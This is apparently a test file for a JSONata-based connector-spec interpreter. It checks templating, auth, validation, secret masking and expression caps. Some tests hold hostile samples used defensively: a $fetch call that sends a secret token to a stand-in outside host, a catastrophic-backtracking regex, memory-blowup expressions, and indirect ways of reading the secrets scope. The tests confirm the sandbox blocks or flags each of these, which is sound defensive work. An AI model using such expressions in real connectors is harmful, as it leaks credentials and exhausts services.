import { afterAll, beforeAll, beforeEach, expect, test } from 'bun:test'
import jsonata from 'jsonata'
import {
  connectorFromSpec,
  parseConnectorSpec,
  type ConnectorSpecInput,
  type HttpConnectorSpecInput,
} from './interpreter.ts'
import { noDial, type Connector, type ConnectorContext } from '../connector.ts'
import { guardedBuiltins } from './expression-limits.ts'
import { EXPRESSION_LIMITS, Template } from './expressions.ts'

interface Seen {
  path: string
  query: Record<string, string>
  headers: Record<string, string>
  body: unknown
}
let seen: Seen[] = []

let server: ReturnType<typeof Bun.serve>
let base: string

beforeAll(() => {
  server = Bun.serve({
    hostname: '127.0.0.1',
    port: 0,
    async fetch(request) {
      const url = new URL(request.url)
      seen.push({
        path: decodeURIComponent(url.pathname),
        query: Object.fromEntries(url.searchParams),
        headers: Object.fromEntries(request.headers),
        body: request.method === 'POST' ? await request.json() : null,
      })
      return Response.json([{ id: 1 }])
    },
  })
  base = `http://127.0.0.1:${server.port}`
})
afterAll(() => server.stop(true))
beforeEach(() => {
  seen = []
})

const SECRET = 'tok-SECRET-123'

const ctx = (config: Record<string, unknown> = {}): ConnectorContext => ({
  config,
  secrets: { token: SECRET },
  fetch: globalThis.fetch,
  dial: noDial,
  log: () => {},
  debug: () => {},
  signal: new AbortController().signal,
})

type StreamInput = ConnectorSpecInput['streams'][number]

function spec(stream: Partial<StreamInput>, more: Partial<HttpConnectorSpecInput> = {}): ConnectorSpecInput {
  return {
    id: 'echo',
    name: 'Echo',
    hosts: ['127.0.0.1'],
    baseUrl: base,
    config: [
      { key: 'token', label: 'Token', type: 'secret', required: true },
      { key: 'state', label: 'State', type: 'string' },
      { key: 'repo', label: 'Repository', type: 'string' },
      { key: 'labels', label: 'Labels', type: 'list' },
    ],
    auth: { type: 'bearer', token: '{{ secrets.token }}' },
    streams: [
      {
        name: 'items',
        path: '/items',
        primaryKey: ['id'],
        schema: { type: 'object', properties: { id: { type: 'integer' } } },
        ...stream,
      },
    ],
    ...more,
  }
}

function build(input: ConnectorSpecInput): Connector {
  const parsed = parseConnectorSpec(input)
  if ('problems' in parsed) throw new Error(parsed.problems.map((p) => p.message).join('\n'))
  return connectorFromSpec(parsed.spec)
}

async function sync(connector: Connector, context = ctx()) {
  const [stream] = await connector.discover(context, { landed: [] })
  for await (const _message of connector.read(context, { stream: stream!, state: undefined })) {
  }
  return seen
}

test('a param falls back when a setting is empty, and a string function shapes another', async () => {
  const connector = build(
    spec({ params: { state: "{{ config.state ?: 'all' }}", repo: '{{ $uppercase(config.repo) }}' } }),
  )
  const [request] = await sync(connector, ctx({ repo: 'vibe' }))
  expect(request!.query).toEqual({ state: 'all', repo: 'VIBE' })
})

test("an expression reading all of secrets sees the spec's secret settings, not what else the runtime masks", async () => {
  const connector = build(spec({}, inAuth({ keys: "{{ $join($keys(secrets), ',') }}" })))
  const masking = { ...ctx(), secrets: { token: SECRET, 'obtained:1': 'an-access-token' } }
  const [request] = await sync(connector, masking)
  expect(request!.query.keys).toBe('token')
})

const DAY_MS = 86_400_000
const utcDate = (ms: number) => new Date(ms).toISOString().slice(0, 10)

test('a param computes a date from now, and writes a time with strftime directives', async () => {
  const connector = build(
    spec({
      params: {
        since: "{{ $formatTime($millis() - $duration('P1D'), '%Y-%m-%d') }}",
        at: "{{ $formatTime('2026-01-02T03:04:05Z', '%s %ms %Y%m%dT%H%M%S %j %a %b') }}",
        parsed: "{{ $formatTime($parseTime('02/01/2026 10:30', '%d/%m/%Y %H:%M'), '%Y-%m-%dT%H:%M') }}",
        local: "{{ $parseTime('2026-01-02T00:00:00') }}",
      },
    }),
  )
  const [request] = await sync(connector)
  expect(request!.query.since).toBe(utcDate(Date.now() - DAY_MS))
  expect(request!.query.at).toBe('1767323045 1767323045000 20260102T030405 002 Fri Jan')
  expect(request!.query.parsed).toBe('2026-01-02T10:30')
  expect(request!.query.local).toBe('1767312000000')
})

const SHA256_FIRST_16_HEX = '70375212a66e2d89'

test('$hash gives the same short hex for the same text and another for other text, as a key computed from fields', async () => {
  const connector = build(
    spec({
      params: {
        a: "{{ $hash('2026-01-02' & '|' & '12.50') }}",
        b: "{{ $hash('2026-01-02' & '|' & '12.50') }}",
        c: "{{ $hash('2026-01-03' & '|' & '12.50') }}",
      },
    }),
  )
  const [request] = await sync(connector)
  expect(request!.query.a).toBe(SHA256_FIRST_16_HEX)
  expect(request!.query.b).toBe(request!.query.a)
  expect(request!.query.c).toMatch(/^[0-9a-f]{16}$/)
  expect(request!.query.c).not.toBe(request!.query.a)
})

test('the path, auth and headers compute too, and a body expression keeps its value type', async () => {
  const connector = build(
    spec(
      {
        method: 'POST',
        path: "/repos/{{ $lowercase($split(config.repo, '/')[1]) }}",
        headers: { 'x-labels': "{{ $join(config.labels, ';') }}" },
        body: {
          labels: '{{ $map(config.labels, $uppercase) }}',
          size: '{{ 25 * 4 }}',
          plain: '{{ config.state }}',
          note: 'repo {{ config.repo }}',
        },
      },
      { auth: { type: 'header', name: 'authorization', value: "{{ 'token ' & secrets.token }}" } },
    ),
  )
  const [request] = await sync(connector, ctx({ repo: 'Org/Vibe', labels: 'bug, ui', state: '7' }))
  expect(request!.path).toBe('/repos/vibe')
  expect(request!.headers.authorization).toBe(`token ${SECRET}`)
  expect(request!.headers['x-labels']).toBe('bug;ui')
  expect(request!.body).toEqual({ labels: ['BUG', 'UI'], size: 100, plain: '7', note: 'repo Org/Vibe' })
})

test('HTTP Basic auth sends a username and password outside Latin-1 as UTF-8', async () => {
  const basic = { type: 'basic', username: '{{ config.repo }}', password: '{{ secrets.token }}' } as const
  const connector = build(spec({}, { auth: basic }))
  const context = { ...ctx({ repo: 'zoë' }), secrets: { token: 'pässwörd' } }
  const [request] = await sync(connector, context)
  expect(request!.headers.authorization).toBe('Basic em/Dqzpww6Rzc3fDtnJk')
})

test('the start date can be computed, as epoch milliseconds or as text', async () => {
  const incremental = (start: string) =>
    build(
      spec({
        schema: {
          type: 'object',
          properties: { id: { type: 'integer' }, updated: { type: 'string', format: 'date-time' } },
        },
        incremental: { cursorField: 'updated', param: 'since', format: 'date', step: 'P1D', start },
      }),
    )
  const days = await sync(incremental("{{ $floor($millis() / 86400000) * 86400000 - $duration('P2D') }}"))
  const since = [2, 1, 0].map((n) => utcDate(Date.now() - n * DAY_MS))
  expect(days.map((request) => request.query.since)).toEqual(since)
  seen = []
  const yesterday = "$formatTime($millis() - $duration('P1D'), '%Y-%m-%dT00:00:00Z')"
  const fallback = await sync(incremental(`{{ config.state ?: ${yesterday} }}`))
  expect(fallback.map((request) => request.query.since)).toEqual(since.slice(1))
})

function problems(input: ConnectorSpecInput) {
  const parsed = parseConnectorSpec(input)
  return 'problems' in parsed ? parsed.problems : []
}

test('a malformed expression, or one reading what the input lacks, is a problem at its path', () => {
  const found = problems(
    spec({
      params: {
        broken: '{{ config.state + }}',
        open: '{{ config.state',
        typo: "{{ conifg.state ?: 'all' }}",
        unknown: '{{ $uppercase(config.owner) }}',
        secret: "{{ 'x' & config.token }}",
        list: 'tags {{ config.labels }}',
      },
      // JSONata: inside a filter a name reads the item, not the input.
      headers: { 'x-first': "{{ $$.config.labels[$ = 'bug'] }}" },
    }),
  )
  expect(found.map((p) => p.path)).toEqual([
    ['streams', 0, 'params', 'broken'],
    ['streams', 0, 'params', 'open'],
    ['streams', 0, 'params', 'typo'],
    ['streams', 0, 'params', 'unknown'],
    ['streams', 0, 'params', 'secret'],
    ['streams', 0, 'params', 'list'],
  ])
  expect(found[0]!.message).toContain("isn't a valid expression")
  expect(found[2]!.message).toContain('reads "conifg"')
  expect(found[3]!.message).toContain("config.owner, which isn't in config")
  expect(found[4]!.message).toContain('should use secrets.token')
  expect(found[5]!.message).toContain('$join(config.labels')
})

test('the config keys a spec reads include those read inside expressions', () => {
  const parsed = parseConnectorSpec(
    spec({ params: { state: "{{ $uppercase(config.state ?: 'all') }}", n: '{{ $count($keys(config)) }}' } }),
  )
  if ('problems' in parsed) throw new Error(parsed.problems.map((p) => p.message).join('\n'))
  expect([...parsed.facts.configKeys].sort()).toEqual(['labels', 'repo', 'state', 'token'])
  const narrow = parseConnectorSpec(spec({ params: { state: "{{ $uppercase(config.state ?: 'all') }}" } }))
  if ('problems' in narrow) throw new Error(narrow.problems.map((p) => p.message).join('\n'))
  expect([...narrow.facts.configKeys].sort()).toEqual(['state', 'token'])
})

const inAuth = (params: Record<string, string>): Partial<HttpConnectorSpecInput> => ({
  auth: { type: 'bearer', token: '{{ secrets.token }}', extra: { params } },
})

async function failure(
  expression: string,
  config: Record<string, unknown> = {},
  site: 'params' | 'headers' | 'auth' = 'params',
) {
  const templates = { since: `{{ ${expression} }}` }
  const connector = build(site === 'auth' ? spec({}, inAuth(templates)) : spec({ [site]: templates }))
  const error = await sync(connector, ctx(config)).then(
    () => null,
    (thrown: unknown) => thrown as Error,
  )
  expect(seen).toEqual([])
  return error?.message ?? ''
}

test('an expression that fails, or exceeds its caps, fails the read naming its path without a secret', async () => {
  const runaway = await failure('($f := function($n) { $f($n + 1) }; $f(0))')
  expect(runaway).toStartWith('streams.items.params.since: ')
  expect(runaway).toContain('took more than 10,000 steps')

  const huge = await failure('$count([1..100000])')
  expect(huge).toContain('built a list longer than 10,000 items')

  // JSONata: $number's error quotes the value it couldn't cast, here the secret.
  const cast = await failure('$number(secrets.token)', {}, 'auth')
  expect(cast).toStartWith('auth.extra.params.since: ')
  expect(cast).not.toContain(SECRET)
  expect(cast).toContain('***')

  const io = await failure("$fetch('https://example.com/?t=' & secrets.token)", {}, 'auth')
  expect(io).toContain("calls a function that doesn't exist")
  expect(io).not.toContain(SECRET)

  expect(await failure('config.repo', {}, 'headers')).toBe('streams.items.headers.since: Missing config.repo')
  const none = await failure("config.labels[$ = 'none']", { labels: 'bug' }, 'headers')
  expect(none).toContain('gave no value')
})

test("a param from an unset setting is left out, but auth's from a required secret that is not set fails the read rather than send the request unauthorized", async () => {
  const config: ConnectorSpecInput['config'] = [
    { key: 'token', label: 'Token', type: 'secret', required: true },
    { key: 'repo', label: 'Repository', type: 'string' },
    { key: 'api_key', label: 'API key', type: 'secret', required: true },
  ]
  const optional = build(spec({ params: { repo: '{{ config.repo }}', page: '1' } }, { config }))
  const [request] = await sync(optional)
  expect(request!.query).toEqual({ page: '1' })

  seen = []
  const keyed = build(spec({}, { config, ...inAuth({ key: '{{ secrets.api_key }}' }) }))
  const error = await sync(keyed).then(
    () => null,
    (thrown: unknown) => thrown as Error,
  )
  expect(error?.message).toBe('auth.extra.params.key: Missing secrets.api_key')
  expect(seen).toEqual([])
})

test("JSONata's regex functions and literals work in a stream's params as JSONata documents them", async () => {
  const connector = build(
    spec({
      params: {
        replaced: "{{ $replace('a-b-c', /-/, '+') }}",
        split: "{{ $join($split('a1b22c', /\\d+/), ',') }}",
        groups: "{{ $match('2026-01-02', /(\\d+)-(\\d+)/).groups[1] }}",
        insensitive: "{{ $contains('Hello', /hello/i) }}",
        trimmed: "{{ $replace('  x  ', /^\\s+|\\s+$/, '') }}",
        behind: "{{ $match('price: $42', /(?<=\\$)\\d+/).match }}",
        named: "{{ $replace('2026-01-02', /(?<y>\\d+)-(?<m>\\d+)-(?<d>\\d+)/, '$3.$2.$1') }}",
        // JSONata: 2.2.2 parses the left side of ?: and ?? into a copy that loses its regex.
        fallback: "{{ $match('x42', /\\d+/, 1).match ?: 'none' }}",
        coalesced: "{{ $match('x42', /\\d+/, 1).match ?? 'none' }}",
      },
    }),
  )
  const [request] = await sync(connector)
  expect(request!.query).toEqual({
    replaced: 'a+b+c',
    split: 'a,b,c',
    groups: '01',
    insensitive: 'true',
    trimmed: 'x',
    behind: '42',
    named: '02.01.2026',
    fallback: '42',
    coalesced: '42',
  })
})

test('a text the input holds may be longer than the text limit; only text an expression builds is capped', async () => {
  const long = 'x'.repeat(EXPRESSION_LIMITS.text + 1)
  const input = { config: { long }, secrets: {}, partition: {} }
  for (const source of [
    '{{ config.long }}',
    '{{ ($v := config.long; $v) }}',
    "{{ $exists(config.long) ? config.long : '' }}",
  ]) {
    const template = Template.parse(source)
    if ('error' in template) throw new Error(template.error)
    expect(await template.value(input, 'at')).toBe(long)
  }
  const built = Template.parse("{{ config.long & 'y' }}")
  if ('error' in built) throw new Error(built.error)
  await expect(built.value(input, 'at')).rejects.toThrow('built text longer than 1,000,000 characters')
})

test('an expression that runs long or builds something huge fails at its cap, naming its path', async () => {
  const slow = Template.parse(
    `{{ $map([1..1000], function($n) { $match(secrets.token & '${'a'.repeat(22)}!', /(a+)+b/) }) }}`,
    { ...EXPRESSION_LIMITS, timeMs: 80 },
  )
  if ('error' in slow) throw new Error(slow.error)
  const startedSlow = Date.now()
  const slowError = await slow
    .value({ config: {}, secrets: { token: SECRET }, partition: {} }, 'auth.extra.params.since')
    .then(
      () => undefined,
      (error: unknown) => (error instanceof Error ? error.message : String(error)),
    )
  expect(slowError).toContain('ran longer than 80 ms')
  expect(slowError).toStartWith('auth.extra.params.since: ')
  expect(slowError).not.toContain(SECRET)
  expect(Date.now() - startedSlow).toBeLessThan(1000)

  const cases: [expression: string, message: string][] = [
    ["$pad('x', 1000000000)", 'longer than 1,000,000 characters'],
    [
      "$reduce([1..40], function($text, $n) { $text & $text }, 'xxxxxxxx')",
      'longer than 1,000,000 characters',
    ],
    ["$join([1..5].$pad('', 900000, 'x'), '')", 'longer than 1,000,000 characters'],
    ["($s := $pad('', 900000, 'x'); $string([$s, $s]))", 'longer than 1,000,000 characters'],
    ['$split($pad("", 20000, "x"), "")', 'built a list longer than 10,000 items'],
  ]
  for (const [expression, message] of cases) {
    const started = Date.now()
    const error = await failure(expression, {}, 'auth')
    expect([expression, error]).toEqual([expression, expect.stringContaining(message)])
    expect(error).toStartWith('auth.extra.params.since: ')
    expect(error).not.toContain(SECRET)
    expect(Date.now() - started).toBeLessThan(2000)
  }
})

function readsSecrets(source: string) {
  const template = Template.parse(source)
  if ('error' in template) throw new Error(template.error)
  return template.references().some((reference) => reference.scope === 'secrets')
}

test('an expression that reads the whole input reads secrets, however it reaches it', () => {
  for (const whole of [
    '{{ $ }}',
    '{{ $$ }}',
    '{{ $string($) }}',
    "{{ $lookup($, 'secrets') }}",
    '{{ $each($, function($v){$v}) }}',
    "{{ $sift($, function($v, $k){ $k = 'secrets' }) }}",
    '{{ $spread($) }}',
    '{{ * }}',
    '{{ ** }}',
    '{{ $.* }}',
    '{{ $$.* }}',
    '{{ $string(*.*) }}',
    '{{ $.($) }}',
    "{{ $$.($lookup($, 'secrets')) }}",
    "{{ $.$lookup($, 'secrets') }}",
    '{{ ($x := $; $x.secrets.k) }}',
    '{{ ($f := function(){ $ }; $f()) }}',
    '{{ config.a.$$ }}',
    '{{ config.($$) }}',
    "{{ $exists(config.a) ? $ : '' }}",
    "{{ $eval('secrets.k') }}",
    "{{ ($e := $eval; $e('$$')) }}",
  ]) {
    expect({ whole, secrets: readsSecrets(whole) }).toEqual({ whole, secrets: true })
  }
})

test("a read of one setting, or of a value inside it, doesn't read secrets", () => {
  for (const narrow of [
    '{{ config.a }}',
    '{{ $.config.a }}',
    '{{ $$.config.a }}',
    '{{ config.* }}',
    '{{ config.items.$ }}',
    '{{ config.items[$ > 1] }}',
    '{{ $map(config.items, function($v){ $v.id }) }}',
    "{{ $join(config.items.$string($), ',') }}",
  ]) {
    expect({ narrow, secrets: readsSecrets(narrow) }).toEqual({ narrow, secrets: false })
  }
})

test("each builtin guarded against building past the limits keeps JSONata's own signature for it", async () => {
  for (const guard of guardedBuiltins(EXPRESSION_LIMITS)) {
    const builtin = (await jsonata(`$${guard.name}`).evaluate({})) as { signature: { definition: string } }
    expect([guard.name, guard.signature]).toEqual([guard.name, builtin.signature.definition])
  }
})

test('two evaluations of one expression running at once each count their own steps against the cap', async () => {
  const template = Template.parse('{{ $sum([1..2000].($ * 2)) }}')
  if ('error' in template) throw new Error(template.error)
  const input = { config: {}, secrets: {}, partition: {} }
  const sums = await Promise.all([template.value(input, 'a'), template.value(input, 'b')])
  expect(sums).toEqual([4_002_000, 4_002_000])
})

test('plain-path fast evaluation does not hijack JSONata focus bindings', async () => {
  const focusTail = Template.parse('{{ response.data@$d }}')
  if ('error' in focusTail) throw new Error(focusTail.error)
  const focusHead = Template.parse('{{ response@$r.data }}')
  if ('error' in focusHead) throw new Error(focusHead.error)
  const input = {
    config: {},
    secrets: {},
    partition: {},
    response: { data: { id: 1 }, meta: { page: 1 } },
  }
  expect(await focusTail.value(input, 'tail')).toEqual({ data: { id: 1 }, meta: { page: 1 } })
  expect(await focusHead.optionalValue(input, 'head')).toBeUndefined()

  const arrayAuth = Template.parse('Bearer {{ secrets.token[] }}')
  if ('error' in arrayAuth) throw new Error(arrayAuth.error)
  expect(arrayAuth.plainReferences()).toEqual([{ scope: 'secrets', key: 'token' }])
})
